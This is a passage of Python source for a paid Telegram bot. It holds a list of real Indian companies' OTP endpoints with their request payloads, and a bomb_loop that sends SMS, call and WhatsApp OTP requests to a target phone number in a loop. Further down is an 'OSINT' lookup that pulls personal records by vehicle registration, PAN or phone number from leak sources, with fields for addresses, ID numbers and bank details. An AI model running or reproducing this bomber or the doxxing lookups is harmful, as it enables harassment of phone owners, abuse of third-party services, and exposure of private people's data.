    {"name":"Spencer's","url":"https://jiffy.spencers.in/user/auth/otp/send","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"PayMe India","url":"https://api.paymeindia.in/api/v2/authentication/phone_no_verify/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"phone":"{p}","app_signature":"S10ePIIrbH3"}}'},
    {"name":"Shopper's Stop","url":"https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","type":"SIGNIN_WITH_MOBILE"}}'},
    {"name":"Hyuga Auth","url":"https://hyuga-auth-service.pratech.live/v1/auth/otp/generate","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"BigCash","url":lambda p:f"https://www.bigcash.live/sendsms.php?mobile={p}&ip=192.168.1.1","method":"GET","headers":{"Referer":"https://www.bigcash.live/games/poker"},"data":None},
    {"name":"Lifestyle Stores","url":"https://www.lifestylestores.com/in/en/mobilelogin/sendOTP","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"signInMobile":"{p}","channel":"sms"}}'},
    {"name":"WorkIndia","url":lambda p:f"https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={p}&version_number=623","method":"GET","headers":{},"data":None},
    {"name":"PokerBaazi","url":"https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","mfa_channels":"phno"}}'},
    {"name":"My11Circle","url":"https://www.my11circle.com/api/fl/auth/v3/getOtp","method":"POST","headers":{"Content-Type":"application/json;charset=UTF-8"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"MamaEarth","url":"https://auth.mamaearth.in/v1/auth/initiate-signup","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"HomeTriangle","url":"https://hometriangle.com/api/partner/xauth/signup/otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"HealthMug","url":"https://api.healthmug.com/account/createotp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"Vyapar","url":lambda p:f"https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile={p}","method":"GET","headers":{},"data":None},
    {"name":"Kredily","url":"https://app.kredily.com/ws/v1/accounts/send-otp/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"Tata Motors","url":"https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","sendOtp":"true"}}'},
    {"name":"Moglix","url":"https://apinew.moglix.com/nodeApi/v1/login/sendOTP","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","buildVersion":"24.0"}}'},
    {"name":"TrulyMadly","url":"https://app.trulymadly.com/api/auth/mobile/v1/send-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","locale":"IN"}}'},
    {"name":"Apna","url":"https://production.apna.co/api/userprofile/v1/otp/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","hash_type":"play_store"}}'},
    {"name":"Swipe","url":"https://app.getswipe.in/api/user/mobile_login","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","resend":true}}'},
    {"name":"More Retail","url":"https://omni-api.moreretail.in/api/v1/login/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","hash_key":"XfsoCeXADQA"}}'},
    {"name":"Country Delight","url":"https://api.countrydelight.in/api/v1/customer/requestOtp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","platform":"Android","mode":"new_user"}}'},
    {"name":"Rapido","url":"https://customer.rapido.bike/api/otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
    {"name":"TooToo","url":"https://tootoo.in/graphql","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"query":"query sendOtp($mobile_no: String!, $resend: Int!) {{ sendOtp(mobile_no: $mobile_no, resend: $resend) {{ success __typename }} }}","variables":{{"mobile_no":"{p}","resend":0}}}}'},
    {"name":"ConfirmTkt","url":lambda p:f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={p}","method":"GET","headers":{},"data":None},
    {"name":"BetterHalf","url":"https://api.betterhalf.ai/v2/auth/otp/send/","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","isd_code":"91"}}'},
    {"name":"Charzer","url":"https://api.charzer.com/auth-service/send-otp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}","appSource":"CHARZER_APP"}}'},
    {"name":"Nuvama Wealth","url":"https://nma.nuvamawealth.com/edelmw-content/content/otp/register","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobileNo":"{p}","emailID":"test@example.com"}}'},
    {"name":"Mpokket","url":"https://web-api.mpokket.in/registration/sendOtp","method":"POST","headers":{"Content-Type":"application/json"},"data":lambda p:f'{{"mobile":"{p}"}}'},
]
BOMB_APIS = CALL_APIS + SMS_APIS + WHATSAPP_APIS
active_bombs = {}

async def bomb_loop(update, context, phone, message):
    user_id = update.effective_user.id
    apis = get_all_bomb_apis(); total_apis = len(apis)
    total_success = 0; total_fail = 0; iteration = 0; start_time = datetime.now()
    last_fj_check = 0.0
    stopped_by_fj = False
    while True:
        if context.user_data.get("stop_bomb", False): break
        now_ts = time.time()
        if not is_admin(user_id) and (now_ts - last_fj_check >= 15.0):
            last_fj_check = now_ts
            fj_ok, fj_missing, fj_errors = await check_force_join_detailed(user_id, context)
            if not fj_ok:
                stopped_by_fj = True
                if fj_missing:
                    try:
                        await context.bot.send_message(
                            chat_id=user_id,
                            text="⚠️ <b>Bomb stopped!</b>\nYou left the required channel(s). Please rejoin and tap <b>✅ Verify</b>.",
                            parse_mode="HTML",
                            reply_markup=force_join_keyboard(fj_missing),
                        )
                    except Exception:
                        pass
                elif fj_errors:
                    await _notify_admins_fj_error(context, fj_errors)
                break
        iteration += 1
        results = await asyncio.gather(*[send_one_bomb(api, phone) for api in apis], return_exceptions=True)
        success = sum(1 for r in results if r is True); failed = total_apis - success
        total_success += success; total_fail += failed
        elapsed = int((datetime.now() - start_time).total_seconds())
        try: await message.edit_text(f"💣 **BOMB LIVE** 💣\n━━━━━━━━━━━━━━━━━━━━━━\n📞 `{phone}`\n⏱️ `{elapsed}s` | 🔄 `#{iteration}`\n✅ `{success}/{total_apis}` | ❌ `{failed}`\n📊 Total ✅ `{total_success}` | ❌ `{total_fail}`\n━━━━━━━━━━━━━━━━━━━━━━\n⏳ Press **🛑 Stop Bomb**", parse_mode="Markdown")
        except: pass
        await asyncio.sleep(0.05)
    stop_title = "Bomb Stopped (Channel Left)" if stopped_by_fj else "Bomb Stopped"
    try: await message.edit_text(f"✅ **{stop_title}**\n━━━━━━━━━━━━━━━━━━━━━━\n📞 `{phone}`\n🔄 Cycles: `{iteration}`\n✅ Hits: `{total_success}`\n❌ Failed: `{total_fail}`\n⏱️ `{int((datetime.now() - start_time).total_seconds())}s`", parse_mode="Markdown", reply_markup=get_keyboard(user_id))
    except: await context.bot.send_message(chat_id=user_id, text=f"✅ {stop_title}. Hits: {total_success}", reply_markup=get_keyboard(user_id))
    active_bombs.pop(user_id, None)

async def send_one_bomb(api, phone):
    try:
        session = await get_aio_session()
        url = api["url"]
        if callable(url): url = url(phone)
        elif isinstance(url, str) and "{phone}" in url: url = url.format(phone=phone)
        data = api.get("data")
        if data is not None and callable(data): data = data(phone)
        elif isinstance(data, str) and "{phone}" in data: data = data.replace("{phone}", phone)
        headers = api.get("headers", {}); method = api.get("method", "GET").upper()
        timeout = aiohttp.ClientTimeout(total=8)
        if method == "GET":
            async with session.get(url, headers=headers, timeout=timeout) as r: return r.status < 400
        elif method == "POST":
            ct = headers.get("Content-Type", "")
            if ct.startswith("application/json"):
                try: js = json.loads(data) if data else None
                except: js = None
                async with session.post(url, json=js, headers=headers, timeout=timeout) as r: return r.status < 400
            async with session.post(url, data=data, headers=headers, timeout=timeout) as r: return r.status < 400
        return False
    except Exception: return False

# ==================== CLEANER & PROFESSIONAL FORMATTER ====================
def clean_response_data(data, button=None):
    if isinstance(data, list):
        return [clean_response_data(item, button) for item in data if item is not None]
    if not isinstance(data, dict): return data
    hidden = {h.lower().strip() for h in load_hidden_fields()}
    if button: hidden.update({h.lower().strip() for h in get_button_hidden_fields(button)})
    junk_phrases = [
        "tg id to num", "family-info", "this is demo", "sample data", "abhigyan",
        "viraj", "dark-info.site", "darknetwork.site", "hittadmin", "https://t.me/",
        "apikey", "api key", "powered by", "buy apis", "ifsc-info", "gst-to-info", "bizft",
        "altaf", "your_father_786k", "provided for educational and research purposes",
        "dm on telegram to buy api",
    ]
    cleaned = {}
    for k, v in data.items():
        ks = str(k).strip()
        kl = ks.lower()
        if kl in hidden or ks in ("N-A", "n-a") or "\u3164" in ks: continue
        if any(kw in kl for kw in ("powered by", "apikey", "api key", "api_key")): continue
        if isinstance(v, str):
            vl = v.lower().strip()
            if vl in ("demo", "sample", "this is demo"): continue
            if any(kw in vl for kw in junk_phrases): continue
            cleaned[ks] = v
        elif isinstance(v, dict):
            cn = clean_response_data(v, button)
            if cn: cleaned[ks] = cn
        elif isinstance(v, list):
            cl = []
            for item in v:
                if isinstance(item, dict):
                    ci = clean_response_data(item, button)
                    if ci: cl.append(ci)
                elif isinstance(item, str):
                    il = item.lower().strip()
                    if il not in ("demo", "sample", "this is demo") and not any(kw in il for kw in junk_phrases):
                        cl.append(item)
                elif item is not None:
                    cl.append(item)
            if cl: cleaned[ks] = cl
        elif v is not None:
            cleaned[ks] = v
    return cleaned

_ACRONYMS = {
    "id", "upi", "vpa", "ifsc", "gst", "gstin", "pan", "rc", "ip", "url", "dob",
    "isp", "asn", "tg", "sim", "gps", "pin", "api", "pdf", "sms", "otp", "imei",
    "imsi", "mcc", "mnc", "lac", "cid", "alt", "uid", "as", "lat", "lon", "lng",
    "micr", "rtgs", "neft", "imps", "rto", "cc", "hp", "cn", "yr", "pk", "in",
}

def _prettify_key(key):
    s = str(key).replace("_", " ").replace("-", " ")
    s = re.sub(r'([a-z0-9])([A-Z])', r'\1 \2', s)
    parts = []
    for p in s.split():
        pl = p.lower()
        if pl in _ACRONYMS:
            parts.append(pl.upper())
        else:
            parts.append(p.capitalize())
    return " ".join(parts) or str(key)

def _field_emoji(key):
    kl = str(key).lower()
    if any(x in kl for x in ("father", "fname", "parent", "s/o", "c/o", "w/o", "guardian")): return "👨"
    if any(x in kl for x in ("mother", "mname")): return "👩"
    if any(x in kl for x in ("full_name", "fullname", "owner", "holder", "name", "beneficiary")): return "👤"
    if any(x in kl for x in ("mobile", "phone", "number", "num", "contact", "tel", "alt", "whatsapp")): return "📞"
    if any(x in kl for x in ("email", "mail")): return "📧"
    if any(x in kl for x in ("address", "addr", "street", "locality", "house", "building")): return "📍"
    if any(x in kl for x in ("city", "district", "dist", "state", "circle", "region", "country", "zip", "pincode", "pin")): return "🗺️"
    if any(x in kl for x in ("aadhaar", "aadhar", "uid", "id_num", "doc", "license", "dl", "passport", "voter", "ration", "family_id")): return "🆔"
    if any(x in kl for x in ("pan", "gstin", "gst", "tin", "tax")): return "🧾"
    if any(x in kl for x in ("upi", "vpa", "bank", "ifsc", "micr", "branch", "account", "acc", "neft", "rtgs", "imps")): return "💳"
    if any(x in kl for x in ("dob", "birth", "age", "date", "reg_date", "created", "updated", "expiry", "valid")): return "📅"
    if any(x in kl for x in ("gender", "sex")): return "⚧"
    if any(x in kl for x in ("operator", "carrier", "isp", "org", "network", "provider", "telecom", "tower", "cell", "mcc", "mnc", "lac")): return "📡"
    if any(x in kl for x in ("lat", "lon", "lng", "coord", "location", "loc", "geo", "timezone")): return "🧭"
    if any(x in kl for x in ("vehicle", "rc", "chassis", "engine", "model", "maker", "fuel", "color", "colour", "class", "insurance", "puc")): return "🚗"
    if any(x in kl for x in ("username", "handle", "insta", "telegram", "profile", "url", "link", "bio", "website")): return "🔗"
    if any(x in kl for x in ("follower", "following", "post", "count", "total", "member")): return "📊"
    if any(x in kl for x in ("status", "active", "verified", "valid", "state_code")): return "✅"
    return "▪"

def _format_scalar(val):
    if isinstance(val, bool):
        return "Yes" if val else "No"
    s = str(val).strip()
    s = re.sub(r'\s+', ' ', s)
    return s

def _render_obj_lines(obj, depth=0, max_depth=4):
    lines = []
    if not isinstance(obj, dict):
        sv = _format_scalar(obj)
        if sv:
            lines.append(f"<code>{html.escape(sv)}</code>")
        return lines
    pad = "  " * depth
    for k, v in obj.items():
        if v in (None, "", [], {}):
            continue
        label = html.escape(_prettify_key(k))
        icon = _field_emoji(k)
        if isinstance(v, dict):
            sub = _render_obj_lines(v, depth + 1, max_depth)
            if sub and depth < max_depth:
                lines.append(f"{pad}<b>{icon} {label}:</b>")
                lines.extend(sub)
        elif isinstance(v, list):
            if not v:
                continue
            if all(not isinstance(x, (dict, list)) for x in v):
                joined = ", ".join(_format_scalar(x) for x in v if x not in (None, ""))
                if joined:
                    lines.append(f"{pad}{icon} <b>{label}:</b> <code>{html.escape(joined)}</code>")
            elif depth < max_depth:
                lines.append(f"{pad}<b>{icon} {label} ({len(v)}):</b>")
                for idx, item in enumerate(v, 1):
                    if isinstance(item, dict):
                        sub = _render_obj_lines(item, depth + 1, max_depth)
                        if sub:
                            lines.append(f"{pad}  <b>#{idx}</b>")
                            lines.extend(sub)
                    else:
                        sv = _format_scalar(item)
                        if sv:
                            lines.append(f"{pad}  • <code>{html.escape(sv)}</code>")
        else:
            sv = _format_scalar(v)
            if not sv:
                continue
            if str(k).lower() == "raw_response" and len(sv) > 120:
                lines.append(f"<pre>{html.escape(sv[:1500])}</pre>")
            elif len(sv) > 80:
                lines.append(f"{pad}{icon} <b>{label}:</b> {html.escape(sv)}")
            else:
                lines.append(f"{pad}{icon} <b>{label}:</b> <code>{html.escape(sv)}</code>")
    return lines

def _unwrap_records(data):
    if isinstance(data, list):
        return data, {}
    if not isinstance(data, dict):
        return [data], {}
    list_keys = ("data", "results", "result", "records", "items", "details", "info", "members", "matches")
    skip_extra = _API_META_KEYS | {"query"}
    for lk in list_keys:
        if lk in data and isinstance(data[lk], list) and data[lk]:
            extra = {k: v for k, v in data.items() if k != lk and v not in (None, "", [], {}) and str(k).lower() not in skip_extra}
            return data[lk], extra
    for lk in ("data", "result", "results"):
        if lk in data and isinstance(data[lk], dict):
            non_meta = [k for k in data.keys() if k != lk and data[k] not in (None, "", [], {}) and str(k).lower() not in skip_extra]
            if len(data) <= 3 or not non_meta:
                extra = {k: v for k, v in data.items() if k != lk and v not in (None, "", [], {}) and str(k).lower() not in skip_extra}
                # Check nested list inside data
                inner = data[lk]
                for ilk in list_keys:
                    if ilk in inner and isinstance(inner[ilk], list) and inner[ilk]:
                        iextra = {k: v for k, v in inner.items() if k != ilk and v not in (None, "", [], {}) and str(k).lower() not in skip_extra}
                        merged_extra = {**extra, **iextra}
                        return inner[ilk], merged_extra
                return [inner], extra
    return None, data

def format_data_card_html(data, title, query, emoji="🔍", credit_used=False, credits_left=None, add_words=None):
    ts = now_ist().strftime("%d %b %Y, %I:%M %p IST")
    parts = [
        f"╭───────────────────────╮",
        f"│ {emoji} <b>{html.escape(title)}</b>",
        f"╰───────────────────────╯",
        f"🎯 <b>Query:</b> <code>{html.escape(str(query))}</code>",
    ]
    if credit_used and credits_left is not None:
        parts.append(f"💳 <b>Credit:</b> <code>-1</code>  •  <b>Balance:</b> <code>{credits_left}</code>")
    parts.append("━━━━━━━━━━━━━━━━━━━━")

    records, extra = _unwrap_records(data)
    if records is not None:
        if extra:
            extra_lines = _render_obj_lines(extra)
            if extra_lines:
                parts.append("<blockquote>" + "\n".join(extra_lines) + "</blockquote>")
        total_rec = len(records)
        if total_rec > 1:
            parts.append(f"📦 <b>Records Found:</b> <code>{total_rec}</code>\n")
        for idx, rec in enumerate(records, 1):
            rec_lines = _render_obj_lines(rec)
            if not rec_lines:
                continue
            header = f"<b>📄 Record #{idx}</b>" if total_rec > 1 else "<b>📋 Details</b>"
            parts.append(f"{header}\n<blockquote>" + "\n".join(rec_lines) + "</blockquote>")
    else:
        body_lines = _render_obj_lines(data)
        if body_lines:
            parts.append("<blockquote>" + "\n".join(body_lines) + "</blockquote>")
        else:
            parts.append("<i>No displayable fields found.</i>")

    parts.append("━━━━━━━━━━━━━━━━━━━━")
    parts.append(f"🕒 <i>{ts}</i>")

    if add_words:
        for icon, txt in add_words:
            if txt:
                parts.append(f"\n{icon} {html.escape(str(txt))}")

    pb = powered_by_html(prefix="\n")
    if pb:
        parts.append(pb)
    return "\n".join(parts)

def format_data_plain_text(data, title, query):
    ts = now_ist().strftime("%d-%m-%Y %I:%M:%S %p IST")
    sep = "=" * 44
    lines = [
        sep,
        f"  {title}",
        f"  Query : {query}",
        f"  Time  : {ts}",
        sep,
        "",
        json.dumps(data, indent=2, ensure_ascii=False),
        "",
        sep,
    ]
    return "\n".join(lines)

def apply_json_add(data, button):
    if not isinstance(data, dict): return data
    for k, v in get_json_add(button).items(): data[k] = v
    return data

# ==================== APPROVAL REQUIRED ====================
async def show_approval_required(update):
    cfg = load_config()
    owner_uname = cfg.get("owner_username", "Skyler7565").lstrip("@")
    owner_disp = cfg.get("owner_display", f"@{owner_uname}")
    pay = load_payment()
    pay_block = build_payment_message()

    msg = ("🔐 **ACCESS REQUIRED**\n"
           "━━━━━━━━━━━━━━━━━━━━━━\n\n"
           "👋 **Welcome to the Intelligence System!**\n\n"
           "⚠️ **Your credits are exhausted** (or your account is pending approval).\n\n"
           "📌 **How to get access:**\n"
           "• 🔗 Use **Refer & Earn** to get free credits\n"
           "• 🎟️ Use **Redeem Code** for instant credits\n"
           "• 💳 Choose a premium plan below\n"
           "• 💰 Complete payment & click **I Have Paid**\n"
           "• 👤 Contact owner for manual approval\n\n"
           "━━━ 👑 **OWNER** 👑 ━━━\n"
           f"👤 **Owner:** [{owner_disp}](https://t.me/{owner_uname})\n"
           "━━━━━━━━━━━━━━━━━━━━━━")

    if pay_block:
        msg += "\n\n" + pay_block + "\n\n📸 *After payment, click below:*"
    else:
        msg += "\n\n💡 *Contact owner for payment details.*"

    payment_active = pay.get("enabled") and (pay.get("methods") or pay.get("premium_plans") or pay.get("qr_image_file_id"))
    kb_rows = []
    kb_rows.append([InlineKeyboardButton("🔗 Refer & Earn (Free Credits)", callback_data="show_referral")])
    if payment_active:
        kb_rows.append([InlineKeyboardButton("✅ I Have Paid – Request Access", callback_data="ipaid_request")])
    kb_rows.append([
        InlineKeyboardButton(f"💬 Contact {owner_disp[:20]}", url=f"https://t.me/{owner_uname}")
    ])
    kb = InlineKeyboardMarkup(kb_rows)

    qr_file_id = pay.get("qr_image_file_id")
    if payment_active and qr_file_id:
        try:
            caption = msg if len(msg) <= 1024 else msg[:1000] + "...\n\n_(more below)_"
            await update.message.reply_photo(photo=qr_file_id, caption=caption, parse_mode="Markdown", reply_markup=kb)
            if len(msg) > 1024:
                await update.message.reply_text(msg, parse_mode="Markdown", disable_web_page_preview=True)
            return
        except: pass
    await update.message.reply_text(msg, parse_mode="Markdown", reply_markup=kb, disable_web_page_preview=True)

async def show_referral_message(update, context, uid):
    try:
        bot_info = await context.bot.get_me()
        bot_username = bot_info.username
    except:
        bot_username = "YourBot"
    ref_link = f"https://t.me/{bot_username}?start=ref_{uid}"
    ref_credits = get_referral_credits()
    refs = load_referrals()
    my_refs = refs.get(str(uid), [])
    ref_count = len(my_refs)

    msg = ("🔗 **REFER & EARN** 🔗\n"
           "━━━━━━━━━━━━━━━━━━━━━━\n\n"
           f"🎁 **Earn `{ref_credits}` credits per successful referral!**\n\n"
           "📌 **How it works:**\n"
           "1️⃣ Share your referral link with friends\n"
           "2️⃣ They start the bot using your link\n"
           f"3️⃣ You instantly get `{ref_credits}` credits! 🎉\n\n"
           "━━━━━━━━━━━━━━━━━━━━━━\n"
           f"👥 **Your Referrals:** `{ref_count}`\n"
           f"💳 **Total Credits Earned:** `{ref_count * ref_credits}`\n"
           "━━━━━━━━━━━━━━━━━━━━━━\n\n"
           "📤 **Your Referral Link:**\n"
           f"`{ref_link}`\n\n"
           "💡 _Share this link anywhere! No approval or credits required to refer._")

    share_text = "🚀 Join this amazing OSINT bot! Get free credits on signup!"
    share_url = f"https://t.me/share/url?url={ref_link}&text={share_text.replace(' ', '%20')}"
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("📤 Share Link", url=share_url)],
        [InlineKeyboardButton("📋 Copy Link", callback_data="show_ref_link")]
    ])
    await reply_message(update, context, msg, reply_markup=kb, include_user_tag=False)

# ==================== LOOKUP ====================
def _safe_parse_json(r):
    if r.status_code == 0:
        return None, "Connection timeout or network error. Please try again."
    if r.status_code >= 500:
        return None, f"Server error (HTTP {r.status_code}). Please try again later."
    if r.status_code in (401, 403):
        return None, f"API access error (HTTP {r.status_code}). Contact admin."
    raw = (r.text or "").strip()
    if not raw:
        return None, "Empty response from API."
    try:
        return json.loads(raw), None
    except Exception:
        if raw.lower().startswith(("<!doctype html", "<html")):
            return None, "API returned an unexpected webpage. Try again later."
        return {"raw_response": raw}, None

def _is_empty_osint(res_dict):
    if isinstance(res_dict, list):
        return not any(_has_real_data(item) if isinstance(item, (dict, list)) else bool(str(item).strip()) for item in res_dict if item is not None)
    if not isinstance(res_dict, dict) or not res_dict:
        return True
    if res_dict.get("no_results") is True:
        return True
    if res_dict.get("status") in (False, "error", "fail", "failed") and not (res_dict.get("data") or res_dict.get("result") or res_dict.get("results") or res_dict.get("records")):
        return True
    if res_dict.get("success") is False and not (res_dict.get("data") or res_dict.get("result") or res_dict.get("results") or res_dict.get("records")):
        return True
    data_sec = res_dict.get("data")
    if isinstance(data_sec, dict) and data_sec:
        # Handle legacy deeposint dict-of-source-dicts with "title"
        if all(isinstance(sv, dict) and "title" in sv for sv in data_sec.values()):
            return all("no results found" in str(sv.get("title", "")).lower() for sv in data_sec.values())
    return not _has_real_data(res_dict)

async def perform_lookup(update, context, lookup_type, input_text):
    user = update.effective_user; user_id = str(user.id); uid = int(user_id)
    chat = update.effective_chat; chat_type = chat.type
    if not await enforce_force_join_message(update, context, heading="Join Required!"):
        return
    if chat_type in ["group", "supergroup"]: track_group_search(chat.id)
    if check_flood(user_id, f"{lookup_type}:{input_text}"):
        await send_simple(update, "⚠️ *Slow down!* Please wait 60s before repeating the same query."); return
    track_button_use(lookup_type)
    if is_group_only(lookup_type) and chat_type == "private":
        await send_simple(update, "🚫 *This module works in groups only.*"); return
    protected = get_button_protected(lookup_type)
    if protected and input_text.strip().upper() in protected:
        await send_simple(update, "🛡️ *Access Denied* — This value is protected."); return
    spec = get_specific_set_word(lookup_type, input_text)
    if spec:
        await send_simple(update, spec); log_query(user_id, user.first_name, f"{lookup_type}_spec", input_text); return
    sw = get_button_set_word(lookup_type)
    if sw:
        await send_simple(update, sw); log_query(user_id, user.first_name, f"{lookup_type}_setword", input_text); return

    gm = load_global_mode()
    is_perm = is_admin(uid) or is_user_approved(uid) or gm.get("everyone_approved", False)
    if not is_perm:
        current = get_credits(uid)
        if current <= 0:
            await show_approval_required(update); return

    loading = await safe_reply_html(update, f"⏳ <b>{html.escape(user.first_name or 'User')}</b>, fetching intelligence data...")
    d = None; display_query = input_text.strip(); title = "RESULT"; emoji = "🔍"
    try:
        prefix_modes = load_prefix_modes()
        if lookup_type == "vehicle":
            rc = input_text.replace(" ", "").upper()
            display_query = rc; title = "VEHICLE RC INFO"; emoji = "🚗"
            if not rc:
                await safe_edit_html(loading, "❌ <b>Invalid RC number.</b>\n\nSend a valid RC number (e.g. <code>HR26BT2009</code>).")
                return
            api_tmpl = get_api_url('vehicle')
            url = build_api_url(api_tmpl, rc)
            r = await async_fetch(url, timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if (d.get("success") is False or d.get("error") or d.get("error_code") or d.get("status") in (False, "error", "fail", "failed")) and not (d.get("registration_number") or d.get("owner_name") or d.get("chassis_number") or d.get("data") or d.get("result") or d.get("results") or d.get("records")):
                    await safe_edit_html(loading, f"⚠️ <b>Vehicle Not Found</b> for <code>{html.escape(rc)}</code>\n\n<i>No credit was deducted.</i>")
                    return
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list):
                d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>Vehicle Not Found</b> for <code>{html.escape(rc)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "vehicle2":
            q = input_text.strip()
            display_query = q; title = "OSINT SEARCH"; emoji = "🔍"
            if not q:
                await safe_edit_html(loading, "❌ <b>Invalid query.</b>\n\nSend a phone number, email, username, or query (e.g. <code>919950076249</code>).")
                return
            api_tmpl = get_api_url('vehicle2')
            mode = prefix_modes.get("vehicle2", "with_91")
            digits_only = re.sub(r'[^0-9]', '', q)
            is_indian_phone = bool(re.fullmatch(r'[\+\s\-()0-9]+', q)) and len(digits_only) in (10, 11, 12)
            search_query = normalize_phone(q, mode) if is_indian_phone else q
            url = build_api_url(api_tmpl, search_query)
            r = await async_fetch(url, headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}, timeout=30)
            d, err = _safe_parse_json(r)
            if err and search_query == q:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if d is None or _is_empty_osint(d):
                alt_queries = []
                if is_indian_phone:
                    alt = normalize_phone(q, "without_91" if mode == "with_91" else "with_91")
                    if alt and alt != search_query:
                        alt_queries.append(alt)
                if q != search_query and q not in alt_queries:
                    alt_queries.append(q)
                for aq in alt_queries:
                    r_fb = await async_fetch(build_api_url(api_tmpl, aq), headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}, timeout=30)
                    d_fb, _ = _safe_parse_json(r_fb)
                    if d_fb is not None and not _is_empty_osint(d_fb):
                        d = d_fb
                        search_query = aq
                        break
            if d is None or _is_empty_osint(d):
                await safe_edit_html(loading, f"⚠️ <b>No OSINT data found</b> for <code>{html.escape(q)}</code>\n\n<i>No leak records matched your query. No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list):
                d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No OSINT data found</b> for <code>{html.escape(q)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "pan":
            c = input_text.strip().upper()
            display_query = c; title = "PAN CARD INFO"; emoji = "💳"
            if len(c) != 10:
                await safe_edit_html(loading, "❌ <b>Invalid PAN number.</b>\n\nSend 10-character PAN (e.g. <code>ABCDE1234F</code>).")
                return
            api_tmpl = get_api_url('pan')
            r = await async_fetch(build_api_url(api_tmpl, c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    err_msg = _extract_error_msg(d, "PAN not found.")
                    await safe_edit_html(loading, f"⚠️ <b>PAN Not Found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(err_msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type in ("phone", "hi_tek"):
            mode = prefix_modes.get(lookup_type, "without_91")
            c = normalize_phone(input_text, mode)
            title = "PHONE LOOKUP" if lookup_type == "phone" else "HI-TEK LOOKUP"
            emoji = "📱" if lookup_type == "phone" else "⚡"
            display_query = c or input_text.strip()
            if not c or len(c) < 10:
                await safe_edit_html(loading, "❌ <b>Invalid mobile number.</b>\n\nSend a valid 10-digit number (e.g. <code>6264521406</code> or <code>916264521406</code>).")
                return
            api_tmpl = get_api_url(lookup_type)
            r = await async_fetch(build_api_url(api_tmpl, c), timeout=25)
            d, err = _safe_parse_json(r)
            if isinstance(d, dict): d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list): d = clean_response_data(d, lookup_type)
            if d is None or not _has_real_data(d):
                alt = normalize_phone(input_text, "with_91" if mode == "without_91" else "without_91")
                if alt and alt != c:
                    r2 = await async_fetch(build_api_url(api_tmpl, alt), timeout=25)
                    d2, err2 = _safe_parse_json(r2)
                    if isinstance(d2, dict): d2 = apply_json_add(clean_response_data(d2, lookup_type), lookup_type)
                    elif isinstance(d2, list): d2 = clean_response_data(d2, lookup_type)
                    if d2 is not None and _has_real_data(d2):
                        d = d2; display_query = alt
                    elif err and not err2:
                        err = None
            if d is None or not _has_real_data(d):
